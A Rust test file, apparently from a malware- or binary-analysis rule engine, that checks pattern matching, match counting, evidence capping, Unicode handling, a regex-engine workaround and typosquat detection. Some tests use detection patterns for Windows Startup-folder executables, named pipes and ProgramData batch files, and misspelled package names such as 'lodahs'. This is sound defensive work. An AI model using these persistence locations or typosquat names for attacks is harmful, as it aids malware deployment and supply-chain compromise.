    let ctx = create_test_context(&report, content.as_bytes());
    let pattern = "déjà ([0-9.]+)".to_string();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            case_insensitive: true,
            ..TextPattern::default()
        },
        true,
        None,
        &ContentLocationParams::default(),
        &ctx,
        None,
    );
    assert!(result.matched, "the external IP is the match's first group");
    let offsets: Vec<u64> = result
        .evidence
        .iter()
        .flat_map(|evidence| evidence.offsets.iter().copied())
        .collect();
    let want = content.find("DÉJÀ").map(|o| o as u64);
    assert_eq!(offsets, want.into_iter().collect::<Vec<_>>());
}

#[test]
fn binary_text_boolean_stops_after_preserving_capped_evidence() {
    let mut report = create_test_report();
    for i in 0..100 {
        report.strings.push(StringInfo {
            value: format!("prefix token-{i}").into(),
            offset: Some(i * 100),
            encoding: "utf8".into(),
            string_type: None,
            section: None,
            encoding_chain: Vec::new(),
            fragments: None,
        });
    }
    let pattern = "token-[0-9]+".to_string();
    let exceptions = vec![
        serde_json::from_value::<NotException>(serde_json::json!({"regex":"^token-[0-9]$"}))
            .unwrap(),
    ];
    let params = StringParams {
        encoding: None,
        exact: None,
        substr: None,
        regex: Some(&pattern),
        word: None,
        case_insensitive: false,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let ctx = EvaluationContext::test_only_new(&report, &[], FileType::Elf);
    let full = {
        let _count = MatchCountGuard::set(true);
        eval_text(&params, Some(&exceptions), &ctx, None)
    };
    assert_eq!(full.match_count, 90);
    let _boolean = MatchCountGuard::set(false);
    let boolean = eval_text(&params, Some(&exceptions), &ctx, None);
    assert!(boolean.matched);
    assert_eq!(boolean.match_count, crate::types::MAX_EVIDENCE_PER_TRAIT);
    assert_eq!(
        serde_json::to_value(&boolean.evidence).unwrap(),
        serde_json::to_value(&full.evidence).unwrap()
    );
    assert_eq!(boolean.evidence[0].value, "token-10");
    assert_eq!(boolean.evidence[0].location.as_deref(), Some("0x3ef"));
    let _locations = MatchLocationsGuard::set(true);
    let located = eval_text(&params, Some(&exceptions), &ctx, None);
    assert_eq!(located.match_count, full.match_count);
}

#[test]
fn raw_literal_boolean_preserves_first_evidence_and_count_consumers() {
    let report = create_test_report();
    for needle in ["token", "déjà"] {
        let needle = needle.to_string();
        for case_insensitive in [false, true] {
            let value = if case_insensitive {
                needle.to_uppercase()
            } else {
                needle.clone()
            };
            let content = format!(" {value} \n{value}\n{value}\n");
            let ctx = create_test_context(&report, content.as_bytes());
            for kind in ["exact", "substr", "word"] {
                // Raw word matching uses ASCII case folding, including for Unicode literals.
                if kind == "word" && !needle.is_ascii() && case_insensitive {
                    continue;
                }
                let pattern = TextPattern {
                    exact: (kind == "exact").then_some(&needle),
                    substr: (kind == "substr").then_some(&needle),
                    word: (kind == "word").then_some(&needle),
                    case_insensitive,
                    ..TextPattern::default()
                };
                // Exact raw matching also intentionally folds only ASCII.
                if kind == "exact" && !needle.is_ascii() && case_insensitive {
                    continue;
                }
                let run = || {
                    eval_raw(
                        pattern,
                        false,
                        None,
                        &ContentLocationParams::default(),
                        &ctx,
                        None,
                    )
                };
                let full = {
                    let _count = MatchCountGuard::set(true);
                    run()
                };
                assert_eq!(full.match_count, 3, "{kind}/{needle}");
                let _boolean = MatchCountGuard::set(false);
                let boolean = run();
                assert!(boolean.matched);
                assert_eq!(boolean.match_count, 1, "{kind}/{needle}");
                assert_eq!(
                    serde_json::to_value(&boolean.evidence).unwrap(),
                    serde_json::to_value(&full.evidence).unwrap()
                );
                let _locations = MatchLocationsGuard::set(true);
                assert_eq!(run().match_count, full.match_count);
            }
        }
    }
}

#[test]
fn raw_literal_boolean_continues_past_rejected_hits() {
    let report = create_test_report();
    for needle in ["token", "déjà"] {
        let upper = needle.to_uppercase();
        // `not:` judges each hit's own text, so a case-sensitive exception on
        // one casing rejects the first hit and keeps the others.
        let exceptions = vec![
            serde_json::from_value::<NotException>(serde_json::json!({ "exact": upper })).unwrap(),
        ];
        let content = format!(
            "blocked {upper} {} {needle} 45.33.32.156 {} {needle} 45.33.32.156",
            "x".repeat(200),
            "x".repeat(200)
        );
        let ctx = create_test_context(&report, content.as_bytes());
        let needle = needle.to_string();
        let run = || {
            eval_raw(
                TextPattern {
                    substr: Some(&needle),
                    case_insensitive: true,
                    ..TextPattern::default()
                },
                false,
                Some(&exceptions),
                &ContentLocationParams::default(),
                &ctx,
                None,
            )
        };
        let full = {
            let _count = MatchCountGuard::set(true);
            run()
        };
        assert_eq!(full.match_count, 2, "{needle}");
        let _boolean = MatchCountGuard::set(false);
        let boolean = run();
        assert!(boolean.matched);
        assert_eq!(boolean.match_count, 1);
        assert_eq!(
            serde_json::to_value(&boolean.evidence).unwrap(),
            serde_json::to_value(&full.evidence).unwrap()
        );
        assert!(boolean.evidence[0].offsets[0] > 200, "{needle}");
    }
}

#[test]
fn raw_unicode_absence_gate_preserves_lossy_replacement_matches() {
    let report = create_test_report();
    let ctx = create_test_context(&report, b"bad\xffbytes and d\xc3\xa9j\xc3\xa0");
    for (needle, matched) in [
        ("\u{fffd}bytes", true),
        ("déjà", true),
        ("Читы на стенд", false),
    ] {
        let needle = needle.to_string();
        let result = eval_raw(
            TextPattern {
                substr: Some(&needle),
                ..TextPattern::default()
            },
            false,
            None,
            &ContentLocationParams::default(),
            &ctx,
            None,
        );
        assert_eq!(result.matched, matched, "{needle}");
    }
}

#[test]
fn raw_regex_length_bound_survives_many_short_candidates() {
    let report = create_test_report();
    let mut data = b"A!".repeat(10_001);
    data.extend_from_slice(&vec![b'A'; 4096]);
    let ctx = create_test_context(&report, &data);
    let regex = "A+".to_string();
    let result = super::eval_raw(
        TextPattern {
            regex: Some(&regex),
            ..TextPattern::default()
        },
        (Some(4096), None),
        None,
        None,
        &ContentLocationParams::default(),
        &ctx,
        None,
    );
    assert!(
        result.matched,
        "short candidates must not hide a later long match"
    );
}

/// regex-automata 0.4.18's meta engine misses matches when its fully compiled
/// DFA is paired with an auto prefilter in byte mode: `\w\[[^\[\]]*\]\s?\(`
/// finds nothing in `o[0](`, while the lazy DFA, the PikeVM and Unicode mode
/// all find it. Both engines here build with `dfa(false)` for that reason;
/// this pins the behaviour so a config change cannot bring the miss back.
#[test]
fn byte_regex_with_negated_bracket_class_before_optional_space_matches() {
    let hay = b"var o = {}; o[f(1)](2); o[g(\"x\")](3); o[0](); o[1](); o[2]();
";
    for pat in [
        r"\w\[[^\[\]]*\]\s?\(",
        r"\w\[[^\[\]]*\]\s*\(",
        r"[\w$)\]]\s*\[[^\[\]
]*(?:\[[^\[\]
]*\][^\[\]
]*)*\]\s*\(",
    ] {
        let lean = crate::composite_rules::evaluators::compile_bytes_regex(pat, false)
            .expect("pattern compiles");
        let mut n = 0;
        lean.for_each_match(hay, |_, _| {
            n += 1;
            true
        });
        assert_eq!(n, 5, "lean engine on {pat:?}");
        let trait_re = crate::composite_rules::condition::cached_regex(pat).expect("compiles");
        assert_eq!(
            trait_re.find_str(std::str::from_utf8(hay).unwrap()),
            Some("o[f(1)]("),
            "trait engine on {pat:?}"
        );
    }
}

/// An escaped backslash before `P`, `p` or `u` is a path separator, not a
/// Unicode escape: these patterns must stay on the byte engine, which never
/// transcodes the file.
#[test]
fn unicode_escapes_are_read_in_pairs() {
    for ascii in [
        r"Microsoft\\Windows\\Start Menu\\Programs\\Startup\\[^\\\x00]{1,64}\.exe",
        r"C:\\Users\\[a-z]+\\AppData",
        r"\\\\\.\\pipe\\[a-z]+",
        r"C:\\ProgramData\\.{1,160}\.bat",
        r"plain\d+\s\w",
    ] {
        assert!(!has_unicode_escape(ascii), "{ascii}");
    }
    for unicode in [
        r"\p{Hangul}{3,}",
        r"A\P{ASCII}",
        r"[\u2000-\u200A]{64}",
        r"dir\\\p{Cyrillic}",
    ] {
        assert!(has_unicode_escape(unicode), "{unicode}");
    }
}

/// `kind: import, is: {typo_of: …}` names no text, so `is:` judges each name.
#[test]
fn a_validator_alone_judges_every_symbol() {
    let typo_of = |dataset: &str| {
        Some(StringValidator::TypoOf(
            crate::datasets::Dataset::named(dataset).expect("dataset"),
        ))
    };
    let imports_match = |name: &str, check: Option<StringValidator>| {
        let mut report = create_test_report();
        report.imports.push(Import::new(name, None));
        let data = vec![];
        let ctx = create_test_context(&report, &data);
        let kind = Some(SymbolKind::Import);
        super::eval_symbol(None, None, None, None, check, kind, None, None, &ctx).matched
    };
    assert!(imports_match("lodahs", typo_of("top-npm-packages")));
    assert!(!imports_match("lodash", typo_of("top-npm-packages")));
    assert!(imports_match("HTTP::Tinyy", typo_of("top-cpan-modules")));
    assert!(!imports_match("lodahs", None));
}
